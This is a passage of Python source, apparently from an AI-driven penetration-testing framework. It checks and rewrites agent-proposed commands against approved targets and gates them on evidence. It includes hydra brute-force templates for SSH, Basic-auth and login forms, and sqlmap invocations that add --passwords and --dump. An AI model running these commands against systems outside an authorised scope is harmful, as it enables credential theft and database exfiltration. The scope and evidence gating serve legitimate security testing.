    binary = str(recipe.get("binary") or recipe_id).strip()
    if binary and not tool_binary_available(binary):
        return None
    required_ports = {str(p) for p in recipe.get("requires_ports", []) if str(p).strip()}
    if required_ports and not (required_ports & observed_open_port_numbers(state)):
        return None
    required_any = {str(t).lower() for t in recipe.get("requires_findings_any", []) if str(t).strip()}
    tags = _finding_tags(state)
    if required_any and not (required_any & tags):
        return None
    approved = list(approved_targets or [])
    scheme, authority = assessment_http_authority(approved, state) if approved else (
        ("https" if _prefer_https(state) else "http"),
        host,
    )
    auth_host, auth_port = _authority_host_port(authority or host)
    prefer_https = scheme == "https" or _prefer_https(state)
    example = str(recipe.get("example_argv") or "").strip()
    if not prefer_https and recipe.get("http_fallback_argv"):
        example = str(recipe.get("http_fallback_argv") or example).strip()
    if not example:
        example = catalog_example_argv(binary) or catalog_example_argv(recipe_id)
    if not example:
        return None
    # Web recipes: substitute full origin when operator gave scheme://host:port.
    recipe_host = auth_host or host
    if recipe_host and str(recipe_host).strip().lower() in _SCHEME_ONLY_HOSTS:
        return None
    web_origin = resolve_playbook_web_origin(approved, state) if approved else None
    if approved and web_origin and any(
        marker in example for marker in ("https://TARGET", "http://TARGET", "-u https://", "-u http://")
    ):
        origin = web_origin.rstrip("/")
        cmd = (
            example.replace("https://TARGET", origin)
            .replace("http://TARGET", origin)
            .replace("TARGET", recipe_host)
        )
    else:
        cmd = example.replace("TARGET", recipe_host)
    if re.search(r"(?i)https?://https?(?:/|:|\s|$)", cmd):
        return None
    if recipe_id == "hydra_http_post_form":
        paths = login_candidate_paths(state)
        if paths:
            cmd = build_hydra_http_post_form(
                auth_host or host, paths[0], port=auth_port, state=state
            )
    if recipe_id == "hydra_http_get_basic":
        paths = auth_protected_paths(state)
        if paths:
            cmd = build_hydra_http_basic(
                auth_host or host,
                paths[0],
                use_https=prefer_https,
                port=auth_port,
                state=state,
            )
    if recipe_id == "hydra_ssh":
        cmd = build_hydra_ssh(auth_host or host)
    if recipe_id in {"sslscan", "testssl.sh"} or binary == "sslscan":
        tls_port = preferred_tls_scan_port(state, approved_targets=approved)
        if recipe_id == "sslscan" or binary == "sslscan":
            cmd = build_sslscan_command(auth_host or host, port=tls_port)
    return cmd


def _finding_done(state: SessionState, tags: Iterable[str]) -> bool:
    have = _finding_tags(state)
    return any(str(tag).lower() in have for tag in tags)


def _command_already_run(state: SessionState, command: str) -> bool:
    key = " ".join((command or "").split())
    return bool(key) and key in state.executed_commands


def next_validation_gated_command(
    state: SessionState,
    *,
    approved_targets: Iterable[str],
    prefer_content_discovery: bool = False,
) -> str | None:
    """Ordered CONFIRM-gated validation default — see ``propose_drain``."""
    from blazar_core.propose_drain import next_validation_gated_command as _next

    return _next(
        state,
        approved_targets=approved_targets,
        prefer_content_discovery=prefer_content_discovery,
    )

def hydra_service_from_command(command: str) -> str | None:
    lowered = (command or "").lower()
    scheme = re.search(r"\b(ssh|ftp|ftps|rdp|mysql|postgres|smb|ldap)://", lowered)
    if scheme:
        return scheme.group(1)
    try:
        stages = _parse_pipeline(command)
    except ValueError:
        return None
    if not stages:
        return None
    args = [str(tok) for tok in stages[0][1:]]
    for token in args:
        key = token.lower()
        if key in _HYDRA_MODULES:
            return key
        if key.startswith("http-") or key.startswith("https-"):
            return key
    return None


def validate_or_rewrite_gated_command(
    command: str,
    state: SessionState,
    *,
    approved_targets: Iterable[str],
    operator_text: str = "",
) -> tuple[str | None, str]:
    """Validate gated argv against recipes/evidence. Returns (cmd|None, feedback).

    Rejects broken hydra argv, SSH bruteforce when port 22 was never observed,
    and missing binaries. May rewrite to a catalog/recipe template.
    """
    text = (command or "").strip()
    if not text:
        return None, "Empty command rejected."
    binary = command_binary(text)
    host = primary_assessment_target(approved_targets) or "TARGET"
    open_ports = observed_open_port_numbers(state)
    tags = _finding_tags(state)
    op = (operator_text or "").lower()

    if binary in {"testssl.sh", "testssl"} and not tool_binary_available("testssl.sh"):
        alt = _recipe_command("sslscan", host, state)
        if alt:
            return alt, (
                "testssl.sh is not installed; prefer already-available sslscan recipe instead."
            )
        return None, "testssl.sh is not installed; skip TLS deep scan (sslscan preferred)."

    if binary and binary in _GATED_BINARY_NAMES and not tool_binary_available(binary):
        return None, f"`{binary}` is not installed on PATH; remove from proposals."

    if binary == "hydra":
        service = hydra_service_from_command(text)
        wants_ssh = "ssh" in op or (service == "ssh")
        wants_web = any(m in op for m in ("login", "bruteforce", "brute force", "hydra", "password"))
        # Garbage argv: cutelayout, -u with URL, missing module, URL inside form path.
        garbage = bool(
            re.search(r"cutelayout|\.ccn\b", text, re.IGNORECASE)
            or re.search(r"(?i)(?:^|\s)-u\s+['\"]?https?://", text)
            or re.search(
                r'(?i)https?(?:-get|-post|-head)?-form\s+"https?://',
                text,
            )
            or service is None
        )
        login_paths = login_candidate_paths(state, approved_targets=approved_targets)
        auth_paths = auth_protected_paths(state, approved_targets=approved_targets)
        has_login_evidence = bool(
            {"login_form", "login_candidate", "basic_auth", "auth_required"} & tags
            or login_paths
            or auth_paths
        )
        if wants_ssh or service == "ssh":
            if "22" not in open_ports:
                return None, (
                    "SSH bruteforce refused: port 22 was never observed open. "
                    "Scan port 22 first (nmap -sT -Pn -T3 -p 22 HOST) or pick a service "
                    "that appears in open_ports."
                )
            recipe = _recipe_command("hydra_ssh", host, state)
            if recipe:
                if garbage or service != "ssh":
                    return recipe, (
                        "Hydra argv invalid or incomplete; rewritten to ssh recipe matching open port 22."
                    )
                return text, ""
            return None, "SSH hydra recipe unavailable (hydra missing?)."
        if service in {"http-get", "https-get", "http-head", "https-head"}:
            if not (tags & {"basic_auth", "auth_required"} or auth_paths):
                return None, (
                    "Hydra Basic http-get refused: no basic_auth / auth_required evidence. "
                    "Fingerprint the 401 path with whatweb first."
                )
            path = auth_paths[0] if auth_paths else "/edit"
            if garbage:
                recipe = build_hydra_http_basic(
                    host,
                    path,
                    use_https=_prefer_https(state) or service.startswith("https"),
                    state=state,
                )
                return recipe, (
                    f"Hydra argv invalid; rewritten to Basic-auth {service} recipe for {path}."
                )
            return text, ""
        if service and service.startswith("http"):
            if not has_login_evidence:
                gob = _recipe_command("gobuster", host, state) or _recipe_command(
                    "feroxbuster", host, state
                )
                if gob:
                    return gob, (
                        "No known login form/path in session evidence. Run content discovery "
                        "(gobuster/ferox) or whatweb on candidates before hydra http-form."
                    )
                return None, (
                    "No login form or login_candidate evidence; refuse hydra http-form for now. "
                    "Discover login paths first."
                )
            if garbage:
                scheme, authority = assessment_http_authority(approved_targets or (), state)
                auth_host, auth_port = _authority_host_port(authority or host)
                if tags & {"basic_auth", "auth_required"} and auth_paths:
                    path = auth_paths[0]
                    return build_hydra_http_basic(
                        auth_host or host,
                        path,
                        use_https=_prefer_https(state) or scheme == "https",
                        port=auth_port,
                        state=state,
                    ), (
                        f"Hydra argv invalid; rewritten to Basic-auth recipe for {path}."
                    )
                path = login_paths[0] if login_paths else "/login"
                # Prefer real login.php over sibling seeds when rewriting model garbage.
                preferred = [p for p in login_paths if p.lower().endswith("login.php")]
                path = (preferred or login_paths or [path])[0]
                recipe = build_hydra_http_post_form(
                    auth_host or host, path, port=auth_port, state=state
                )
                return recipe, (
                    f"Hydra argv invalid; rewritten to http-post-form recipe for {path}."
                )
            # Explicit form module with only Basic/401 evidence → rewrite to Basic.
            if (
                service in {"http-post-form", "https-post-form", "http-get-form", "https-get-form"}
                and tags & {"basic_auth", "auth_required"}
                and auth_paths
                and "login_form" not in tags
            ):
                form_like = [
                    p
                    for p in login_paths
                    if path_looks_like_login(p) or path_triage_family(p) == "login"
                ]
                if not form_like:
                    path = auth_paths[0]
                    return build_hydra_http_basic(
                        host, path, use_https=_prefer_https(state), state=state
                    ), (
                        f"No form login evidence; rewritten http-form hydra to Basic-auth on {path}."
                    )
            return text, ""
        if garbage or service is None:
            # Operator asked bruteforce without a clear open auth service.
            if "22" in open_ports:
                recipe = _recipe_command("hydra_ssh", host, state)
                if recipe:
                    return recipe, (
                        "Hydra argv invalid (missing module / bad -u URL). "
                        "Use template: hydra -L users.txt -P pass.txt -t 4 -w 8 -f ssh://TARGET"
                    )
            if tags & {"basic_auth", "auth_required"} and auth_paths:
                path = auth_paths[0]
                return build_hydra_http_basic(
                    host, path, use_https=_prefer_https(state), state=state
                ), (
                    f"Hydra argv incomplete; using Basic-auth recipe for known path {path} "
                    "(CONFIRM required)."
                )
            if has_login_evidence and wants_web:
                path = login_paths[0] if login_paths else "/login"
                scheme, authority = assessment_http_authority(approved_targets or (), state)
                auth_host, auth_port = _authority_host_port(authority or host)
                return build_hydra_http_post_form(
                    auth_host or host, path, port=auth_port, state=state
                ), (
                    f"Hydra argv invalid; using http-post-form recipe for known path {path} "
                    "(CONFIRM required)."
                )
            gob = _recipe_command("gobuster", host, state)
            if gob:
                return gob, (
                    "Hydra refused: no SSH open and no login form/path known — "
                    "propose gobuster/whatweb first to find login paths. "
                    "Valid web template: hydra -L users -P pass TARGET "
                    "http-post-form \"/login:user=^USER^&pass=^PASS^:F=incorrect\""
                )
            return None, (
                "Hydra refused without login evidence. Required shape: "
                "`hydra -L users.txt -P pass.txt -t 4 -f ssh://HOST` or "
                "`hydra ... HOST https-get \"/path\"` after basic_auth, or "
                "`hydra ... HOST http-post-form \"/path:...\"` after login_candidate."
            )
        return text, ""

    if binary == "nuclei":
        # Ensure severity + silent defaults when model omits them.
        if "-severity" not in text.lower():
            recipe = _recipe_command("nuclei", host, state)
            if recipe:
                return recipe, "Nuclei argv incomplete; rewritten to catalog recipe with -severity medium,high -silent."
        # Preserve operator :port when model drops it (https://host vs https://host:4280/).
        origin = primary_web_origin(approved_targets)
        if origin:
            m = re.search(r"(?i)(-u|--url)\s+(\S+)", text)
            if m:
                raw_url = m.group(2).strip().strip("'\"")
                try:
                    parsed = urlparse(raw_url if "://" in raw_url else f"https://{raw_url}")
                    origin_p = urlparse(origin)
                    if (
                        parsed.hostname
                        and origin_p.hostname
                        and parsed.hostname.lower() == origin_p.hostname.lower()
                        and origin_p.port
                        and parsed.port is None
                        and origin_p.port not in {80, 443}
                    ):
                        fixed = raw_url
                        if "://" not in fixed:
                            fixed = f"{origin_p.scheme}://{fixed}"
                        # Insert :port after hostname
                        host_only = parsed.hostname
                        fixed = re.sub(
                            rf"({re.escape(host_only)})(?=[:/\s]|$)",
                            rf"\1:{origin_p.port}",
                            fixed,
                            count=1,
                        )
                        text = text[: m.start(2)] + fixed + text[m.end(2) :]
                        return (
                            text if "-silent" in text.lower() else f"{text} -silent",
                            f"Restored operator port :{origin_p.port} on nuclei -u URL.",
                        )
                except Exception:
                    pass
        if "-silent" not in text.lower():
            return f"{text} -silent", "Added -silent to nuclei argv."
        return text, ""

    if binary == "blazar-attack":
        parts = text.split()
        if len(parts) < 3:
            origin = primary_web_origin(approved_targets) or f"https://{host}/"
            return (
                build_blazar_attack("login", origin),
                "blazar-attack argv incomplete; rewritten to login module on origin.",
            )
        mode = parts[1].lower()
        # Keep in sync with exploit_engine.ATTACK_MODULES — rewriting tip modules
        # (deserialization/jwt/idor/…) to login caused Stage-2 stuck loops on
        # xss_game when a false deser signal outranked XSS.
        from blazar_core.attack_modules import ATTACK_MODULES as _ATTACK_MODES
        if mode not in _ATTACK_MODES:
            origin = primary_web_origin(approved_targets) or parts[2]
            # Prefer XSS rewrite on xss_game rather than useless login.
            app_hint = ""
            try:
                app_hint = str(infer_app_class(state) or "").strip().lower()
            except Exception:  # noqa: BLE001
                app_hint = ""
            fallback = "xss" if app_hint == "xss_game" else "login"
            return (
                build_blazar_attack(fallback, origin),
                f"Unknown blazar-attack module {mode!r}; rewritten to {fallback}.",
            )
        return text, ""

    if binary == "sqlmap":
        # Refuse speculative sqlmap without an injection signal — prevents long
        # interactive hangs on root URLs after CONFIRM ALL validation walks.
        injection_tags = {
            "sqli",
            "sql_injection",
            "injection",
            "sqlmap_hypothesis",
            "error_based_sqli",
            "blind_sqli",
            "sqli_dumped",
        }
        has_inj = bool(tags & injection_tags) or any(
            "sql" in str(item.get("tag", "")).lower()
            or "inject" in str(item.get("note", "")).lower()
            or "sqli" in str(item.get("note", "")).lower()
            for item in state.findings
        )
        asked = any(
            m in op
            for m in (
                "sqlmap",
                "sql injection",
                "sqli",
                "injection test",
                "dump the db",
                "dump db",
                "dump database",
            )
        )
        if not has_inj and not asked:
            return None, (
                "sqlmap refused: no concrete injection hypothesis in session evidence. "
                "Finish nuclei/content discovery first, or name a parameterized URL."
            )
        # Refuse wp-login.php?redirect_to= / next= wolves without real SQLi hypothesis.
        url_m = re.search(r"(?i)(-u|--url)\s+(\S+)", text)
        raw_url = ""
        if url_m:
            raw_url = url_m.group(2).strip().strip("'\"")
            if sqlmap_url_is_redirectish_only(raw_url) and not asked:
                if not sqlmap_hypothesis_is_actionable(state):
                    return None, (
                        "sqlmap refused: URL looks like a login redirect "
                        f"({raw_url!r}) without a concrete injection hypothesis. "
                        "Need id=/cat=/… style params or error-based SQLi evidence."
                    )
        if has_inj and not asked and not sqlmap_hypothesis_is_actionable(state):
            # Stale redirectish-only sqlmap_hypothesis tags.
            if raw_url and sqlmap_url_is_redirectish_only(raw_url):
                return None, (
                    "sqlmap refused: redirect_to=/next= login URL is not an injection "
                    "hypothesis. Discover a parameterized id=/filter= surface first."
                )
        feedback_bits: list[str] = []
        # Normalize DVWA-style URLs missing Submit=Submit.
        if url_m:
            fixed = raw_url
            if "vulnerabilities/sqli" in fixed.lower() and "submit=" not in fixed.lower():
                sep = "&" if "?" in fixed else "?"
                if "?" not in fixed:
                    fixed = f"{fixed}?id=1&Submit=Submit"
                else:
                    fixed = f"{fixed}{sep}Submit=Submit"
                text = text.replace(raw_url, fixed, 1)
                feedback_bits.append("added Submit=Submit for DVWA SQLi form")
        if "--batch" not in text.lower():
            text = f"{text} --batch"
            feedback_bits.append("added --batch (non-interactive)")
        # Full-offensive: prefer level/risk 2; do not downgrade if operator set higher.
        if "--level" not in text.lower():
            text = f"{text} --level=2"
            feedback_bits.append("added --level=2")
        if "--risk" not in text.lower():
            text = f"{text} --risk=2"
            feedback_bits.append("added --risk=2")
        # Impact proof flags (idempotent).
        for flag in ("--current-user", "--dbs", "--passwords", "--dump"):
            if flag not in text.lower():
                text = f"{text} {flag}"
                feedback_bits.append(f"added {flag}")
        return text, ("; ".join(feedback_bits) if feedback_bits else "")

    if binary in {"gobuster", "feroxbuster", "sslscan", "nikto"}:
        return text, ""

    return text, ""


def finalize_agent_report(
    model_summary: str,
    state: SessionState,
    *,
    reason: str = "",
    phase: str = "",
) -> str:
    """Never emit a blank report; prefer evidence when the model contradicts findings."""
    resolved_phase = _resolve_report_phase(state, reason=reason, phase=phase)
    summary = (model_summary or "").strip()
    synthesized = synthesize_recon_report(
        state, reason=reason or "session evidence", phase=resolved_phase
    )
    if not summary:
        return synthesized
    if report_contradicts_session_evidence(summary, state):
        note = (
            "\n\n[Runtime note] Model report contradicted session evidence "
            "(directory listing / nikto / content paths / nuclei / TLS); "
            "keeping the evidence-backed validation/recon summary."
        )
        return synthesized + note
    # Vague one-liners with remaining evidence → prefer synthesis.
    if len(summary) < 40 and state.evidence_refs:
        return synthesized
    # After validation, never let a weak model narrative overwrite structured findings.
    if resolved_phase == "validation" and _has_significant_validation_findings(state):
        if _model_report_omits_significant_findings(summary, state):
            return (
                synthesized
                + "\n\n[Runtime note] Model report omitted significant validation "
                "findings; keeping the evidence-backed summary."
            )
        # Merge: evidence first, model notes second (non-contradictory addendum).
        return synthesized + "\n\n[Model notes]\n" + summary
    return summary


def _resolve_report_phase(
    state: SessionState, *, reason: str = "", phase: str = ""
) -> str:
    explicit = (phase or "").strip().lower()
    if explicit in {"validation", "recon"}:
        return explicit
    reason_l = (reason or "").lower()
    if "validation" in reason_l:
        return "validation"
    if state.exploit_phase_approved and state.mode == "normal":
        return "validation"
    return "recon"


def _has_significant_validation_findings(state: SessionState) -> bool:
    tags = _finding_tags(state)
    return bool(
        tags
        & {
            "directory_listing",
            "index_of",
            "content_paths",
            "nikto_hits",
            "nuclei_hits",
            "tls_review",
            "open_ports",
            "web_fingerprint",
        }
    )


def _model_report_omits_significant_findings(summary: str, state: SessionState) -> bool:
    """True when model prose ignores concrete validation evidence we already have."""
    text = (summary or "").lower()
    tags = _finding_tags(state)
    if tags & {"directory_listing", "index_of"} and not any(
        marker in text for marker in ("directory", "index of", "indexing", "listing")
    ):
        return True
    if "content_paths" in tags and not any(
        marker in text for marker in ("path", "gobuster", "discovered", "/edit", "content")
    ):
        # Still weak if it claims nothing found.
        if any(
            weak in text
            for weak in (
                "no significant",
                "no findings",
                "nothing of interest",
                "no notable",
            )
        ):
            return True
    if "nikto_hits" in tags and "nikto" not in text and "indexing" not in text:
        if any(weak in text for weak in ("no significant", "no findings", "nothing")):
            return True
    return False


def report_contradicts_session_evidence(summary: str, state: SessionState) -> bool:
    """True when model prose denies or invents over real session findings."""
    if report_contradicts_tls_evidence(summary, state):
        return True
    text = (summary or "").lower()
    tags = _finding_tags(state)
    weak_denials = (
        "no significant findings",
        "no significant finding",
        "no findings",
        "nothing of interest",
        "no vulnerabilities found",
        "no notable findings",
        "nothing significant",
        "no issues found",
        "clean scan",
        "appeared clean",
    )
    significant = tags & {
        "directory_listing",
        "index_of",
        "content_paths",
        "nikto_hits",
        "nuclei_hits",
    }
    if significant and any(phrase in text for phrase in weak_denials):
        return True
    return False


def report_contradicts_tls_evidence(summary: str, state: SessionState) -> bool:
    tls_notes = [
        str(item.get("note", "")).lower()
        for item in state.findings
        if str(item.get("tag", "")).strip().lower() == "tls_review"
    ]
    if not tls_notes:
        return False
    evidence = " ".join(tls_notes)
    text = (summary or "").lower()
    for proto in ("sslv2", "sslv3", "tlsv1.0", "tlsv1.1", "tlsv1", "tlsv1.2", "tlsv1.3"):
        disabled = (
            f"{proto} disabled" in evidence
            or f"{proto}: disabled" in evidence
            or f"{proto} rejected" in evidence
        )
        if not disabled:
            continue
        # Model claimed enabled / vulnerable for a protocol sslscan marked disabled.
        if re.search(rf"{re.escape(proto)}.{{0,40}}(?:enabled|vulnerable|supported)", text):
            return True
        if f"{proto} enabled" in text or f"{proto} is enabled" in text:
            return True
    return False


def is_validation_chat_question(text: str) -> bool:
    """True for advisory follow-ups that should propose next gated runs, not empty reports."""
    lowered = (text or "").lower()
    markers = (
        "idea",
        "what else",
        "what could",
        "other vuln",
        "other vulnerab",
        "what next",
        "next step",
        "what should we",
        "any other",
        "suggestions",
        "recommend",
        "bruteforce",
        "brute force",
        "try hydra",
        "login page",
    )
    return any(marker in lowered for marker in markers)


def upsert_finding(
    state: SessionState,
    *,
    tag: str,
    source: str,
    note: str,
) -> None:
    """Insert or replace a structural finding tag to avoid duplicate open_ports rows.

    Non-structural findings dedupe on tag + normalized note (host/path/vector-ish).
    """
    key = tag.strip().lower()
    note_clean = " ".join((note or "").split())
    source_clean = (source or "").strip()
    if key in _STRUCTURAL_FINDING_TAGS:
        for item in state.findings:
            if str(item.get("tag", "")).strip().lower() == key:
                # Prefer the richer note (e.g. -sV over ports-only) when replacing.
                # Always refresh app_class so web fingerprints can upgrade redis→dvwa.
                old = str(item.get("note", ""))
                if (
                    key == "app_class"
                    or len(note_clean) >= len(old)
                    or key in {"tls_review", "directory_listing", "index_of"}
                ):
                    item["note"] = note_clean
                    item["source"] = source_clean
                return
    # Dedupe identical non-structural notes (same tag + same text).
    note_key = note_clean.lower()[:240]
    for item in state.findings:
        if str(item.get("tag", "")).strip().lower() != key:
            continue
        existing = " ".join(str(item.get("note", "")).split()).lower()[:240]
        if existing == note_key:
            if source_clean and not str(item.get("source", "")).strip():
                item["source"] = source_clean
            return
    state.findings.append({"tag": key, "source": source_clean, "note": note_clean})


def finding_has_receipt(state: SessionState, tag: str) -> bool:
    """True when a finding tag has a non-empty tool/source receipt (not model prose)."""
    key = (tag or "").strip().lower()
    soft = {"", "model", "soft", "llm", "guess", "inferred"}
    for item in state.findings:
        if str(item.get("tag", "")).strip().lower() != key:
            continue
        note = str(item.get("note", "")).strip()
        source = str(item.get("source", "")).strip().lower()
        if note and source and source not in soft and not source.startswith("model"):
            return True
    return False


def _receipt_label(state: SessionState, tag: str) -> str:
    """Short receipt suffix for card notables (source binary / evidence id)."""
    key = (tag or "").strip().lower()
    for item in state.findings:
        if str(item.get("tag", "")).strip().lower() != key:
            continue
        source = str(item.get("source", "")).strip()
        if source:
            return f" [receipt:{source}]"
    return ""


def dedupe_routes_by_identity(state: SessionState) -> int:
    """Collapse duplicate route cards sharing host+path+vector. Returns removed count."""
    seen: dict[str, dict[str, Any]] = {}
    kept: list[dict[str, Any]] = []
    removed = 0
    for item in list(state.routes):
        key = route_identity_key(
            str(item.get("host", "")),
            str(item.get("path", "")),
            str(item.get("vector", "")),
        )
        if key in seen:
            # Prefer proven > open > attempted > closed; keep richer command.
            rank = {"closed": 0, "attempted": 1, "open": 2, "proven": 3}
            old = seen[key]
            old_rank = rank.get(str(old.get("status", "")).lower(), 0)
            new_rank = rank.get(str(item.get("status", "")).lower(), 0)
            if new_rank > old_rank or (
                new_rank == old_rank
                and len(str(item.get("command", ""))) > len(str(old.get("command", "")))
            ):
                kept[kept.index(old)] = item
                seen[key] = item
            removed += 1
            continue
        seen[key] = item
        kept.append(item)
    state.routes = kept
    return removed


def _finding_note(state: SessionState, tag: str) -> str:
    key = tag.strip().lower()
    for item in state.findings:
        if str(item.get("tag", "")).strip().lower() == key:
            note = str(item.get("note", "")).strip()
            if note and not note.startswith("playbook step"):
                return note
    return ""


def assessment_card_target(
    state: SessionState,
    *,
    approved_targets: Iterable[str] | None = None,
) -> str:
    """Prefer remote approved host over loopback assets for card Asset labels."""
    approved = [str(item).strip() for item in (approved_targets or ()) if str(item).strip()]
    primary = primary_assessment_target(approved) if approved else None
    if primary and not is_loopback_host(primary):
        return primary
    for item in state.assets:
        name = str(item.get("name", "")).strip()
        if not name:
            continue
        host = parse_scope_token(name).get("host") or name
        if host and not is_loopback_host(host):
            return primary_assessment_target([name]) or host
    if primary:
        return primary
    for item in state.assets:
        name = str(item.get("name", "")).strip()
        if name:
            return primary_assessment_target([name]) or name
    return "(unspecified target)"


def synthesize_assessment_card(
    state: SessionState,
    *,
    reason: str = "",
    approved_targets: Iterable[str] | None = None,
) -> str:
    """Lightweight validation assessment card (asset / ports / stack / next actions)."""
    approved = [str(item).strip() for item in (approved_targets or ()) if str(item).strip()]
    target = assessment_card_target(state, approved_targets=approved)
    lines: list[str] = [
        f"Assessment card — {target}" + (f" ({reason})." if reason else "."),
        f"Asset: {target}",
    ]
    open_ports = _finding_note(state, "open_ports") or _finding_note(state, "ports")
    if open_ports:
        # Finding note already prefixes "open ports:"; avoid "Open ports: open ports:".
        ports_display = re.sub(r"(?i)^open ports:\s*", "", open_ports).strip() or open_ports
        # Never dump tarpit port spam into the operator card.
        if len(ports_display) > 500 or "tarpit" in ports_display.lower() or "noise" in ports_display.lower():
            if "high-value subset:" in ports_display.lower():
                ports_display = ports_display[:400]
            else:
                ports_display = ports_display[:240] + " … (truncated)"
        lines.append(f"Open ports: {ports_display}")
    else:
        lines.append("Open ports: (none parsed yet)")
    if "port_scan_noise" in _finding_tags(state):
        lines.append(
            "Port scan note: host reported many open ports (likely tarpit) — "
            "Stage 2 prefers operator URL focus + common services."
        )
    stack = (
        _finding_note(state, "web_fingerprint")
        or _finding_note(state, "tech_stack")
        or _finding_note(state, "web_stack")
        or _finding_note(state, "service_versions")
    )
    lines.append(f"Stack: {stack or '(not fingerprinted yet)'}")
    lines.append(format_confirmed_findings_sitrep(state))

    lines.append("Notable findings (receipt-grounded):")
    notables: list[str] = []
    tags = _finding_tags(state)
    if tags & {"directory_listing", "index_of"} and (
        finding_has_receipt(state, "directory_listing")
        or finding_has_receipt(state, "index_of")
        or _finding_note(state, "directory_listing")
        or _finding_note(state, "index_of")
    ):
        notables.append(
            "directory listing / Index of / — "
            + (
                _finding_note(state, "directory_listing")
                or _finding_note(state, "index_of")
                or "observed"
            )
            + (
                _receipt_label(state, "directory_listing")
                or _receipt_label(state, "index_of")
            )
        )
    top_paths = prioritize_content_paths(state, limit=8)
    if top_paths and (
        finding_has_receipt(state, "content_paths") or "content_paths" in tags
    ):
        notables.append(
            "paths: "
            + ", ".join(top_paths)
            + _receipt_label(state, "content_paths")
        )
    elif "content_paths" in tags and finding_has_receipt(state, "content_paths"):
        notables.append(
            "content_paths: "
            + (_finding_note(state, "content_paths") or "recorded")
            + _receipt_label(state, "content_paths")
        )
    catchall = _finding_note(state, "auth_catchall")
    if catchall and finding_has_receipt(state, "auth_catchall"):
        notables.append(
            "auth catch-all (not distinct apps): "
            + catchall[:220]
            + _receipt_label(state, "auth_catchall")
        )
    login_note = _finding_note(state, "login_candidate") or _finding_note(state, "login_form")
    if login_note and (
        finding_has_receipt(state, "login_candidate")
        or finding_has_receipt(state, "login_form")
        or login_note
    ):
        notables.append(
            "login: "
            + login_note
            + (
                _receipt_label(state, "login_candidate")
                or _receipt_label(state, "login_form")
            )
        )
    basic_note = _finding_note(state, "basic_auth")
    if basic_note and "basic" not in (login_note or "").lower() and (
        finding_has_receipt(state, "basic_auth") or basic_note
    ):
        notables.append(
            "basic_auth: " + basic_note[:180] + _receipt_label(state, "basic_auth")
        )
    tls = _finding_note(state, "tls_review")
    if tls and finding_has_receipt(state, "tls_review"):
        notables.append("TLS: " + tls + _receipt_label(state, "tls_review"))
    elif "tls_ports" in tags and finding_has_receipt(state, "tls_ports"):
        notables.append(
            "TLS ports: "
            + (_finding_note(state, "tls_ports") or "present")
            + _receipt_label(state, "tls_ports")
        )
    nikto = _finding_note(state, "nikto_hits")
    if nikto and finding_has_receipt(state, "nikto_hits") and not (
        tags & {"directory_listing", "index_of"}
        and _nikto_note_is_directory_indexing_only(nikto)
    ):
        notables.append("nikto: " + nikto + _receipt_label(state, "nikto_hits"))
    nuclei = _finding_note(state, "nuclei_hits") or _finding_note(state, "nuclei_empty")
    if nuclei and (
        finding_has_receipt(state, "nuclei_hits")
        or finding_has_receipt(state, "nuclei_empty")
        or finding_has_receipt(state, "nuclei_fingerprint")
    ):
        fp = _finding_note(state, "nuclei_fingerprint")
        if "nuclei_empty" in tags and not _finding_note(state, "nuclei_hits"):
            notables.append(
                "nuclei: "
                + nuclei
                + _receipt_label(state, "nuclei_empty")
            )
        else:
            hit_src = _finding_note(state, "nuclei_hits") or nuclei
            hit_lines = [h.strip() for h in hit_src.split(";") if h.strip()]
            fingerprints, others = _partition_nuclei_hits(hit_lines)
            if not fingerprints and fp:
                fingerprints = [fp]
            if fingerprints:
                notables.append(
                    "nuclei fingerprint/version (not confirmed RCE): "
                    + "; ".join(fingerprints)[:220]
                    + (
                        _receipt_label(state, "nuclei_fingerprint")
                        or _receipt_label(state, "nuclei_hits")
                    )
                )
            if others:
                notables.append(
                    "nuclei template match (unconfirmed without oracle): "
                    + "; ".join(others)[:220]
                    + _receipt_label(state, "nuclei_hits")
                )
            if not fingerprints and not others:
                notables.append(
                    "nuclei: "
                    + nuclei
                    + (
                        _receipt_label(state, "nuclei_hits")
                        or _receipt_label(state, "nuclei_empty")
                    )
                )
    if "access_proof" in tags and finding_has_receipt(state, "access_proof"):
        notables.append(
            "access_proof: "
            + (_finding_note(state, "access_proof") or "recorded")
            + _receipt_label(state, "access_proof")
        )
    elif "exploit_signal" in tags and finding_has_receipt(state, "exploit_signal"):
        notables.append(
            "exploit_signal: "
            + (_finding_note(state, "exploit_signal") or "recorded")
            + _receipt_label(state, "exploit_signal")
        )
    if not notables:
        notables.append("(no receipt-backed notables yet; see evidence refs)")
    for item in notables:
        lines.append(f"- {item}")

    remediations = high_level_remediations(state)
    # Optional DuckDuckGo CVE hints when service_product exists (opt-in).
    product = _finding_note(state, "service_product") or ""
    if product:
        for tip in lookup_cve_remediations(product):
            if tip not in remediations:
                remediations.append(tip)
    lines.append("Remediations (high-level, no exploit payloads):")
    for tip in remediations:
        lines.append(f"- {tip}")

    asset_names = [
        str(item.get("name", "")).strip()
        for item in state.assets
        if str(item.get("name", "")).strip()
    ]
    scope = approved or asset_names
    dedupe_routes_by_identity(state)
    lines.append(format_path_triage(state, approved_targets=scope, limit=8))
    lines.append(format_owasp_section(state))
    lines.append(format_exploitation_results(state))
    lines.append(format_campaign_coverage_section(state, approved_targets=scope))
    lines.append(format_open_routes_section(state, limit=8))

    done_tools = sorted(gated_tools_already_run(state))
    if done_tools:
        lines.append("Completed gated checks: " + ", ".join(done_tools))

    lines.append(format_next_actions_plan(state, approved_targets=scope, limit=6))

    evidence_ids = [str(item.get("id", "")) for item in state.evidence_refs if item.get("id")]
    if evidence_ids:
        lines.append(f"Evidence refs: {', '.join(evidence_ids[-8:])}")
    remaining_cmds = list(state.executed_commands[-6:])
    if remaining_cmds:
        lines.append("Commands executed: " + "; ".join(remaining_cmds))
    return "\n".join(lines)


def synthesize_recon_report(
    state: SessionState,
    *,
    reason: str = "",
    phase: str = "",
    approved_targets: Iterable[str] | None = None,
) -> str:
    """Build an evidence-backed recon/validation report (observations only)."""
    assets = [str(item.get("name", "")).strip() for item in state.assets if str(item.get("name", "")).strip()]
    target = assets[0] if assets else "(unspecified target)"
    resolved_phase = _resolve_report_phase(state, reason=reason, phase=phase)
    if resolved_phase == "validation":
        return synthesize_assessment_card(
            state, reason=reason, approved_targets=approved_targets or assets
        )
    title = f"Recon report for {target}"
    lines: list[str] = [
        title + (f" ({reason})." if reason else "."),
        "Observations (no vulnerabilities invented):",
    ]
    # Prefer structured findings with concrete notes, then evidence excerpts.
    used_tags: set[str] = set()
    has_open_ports = any(
        str(item.get("tag", "")).strip().lower() == "open_ports"
        and not str(item.get("note", "")).startswith("playbook step")
        for item in state.findings
    )
    for item in state.findings:
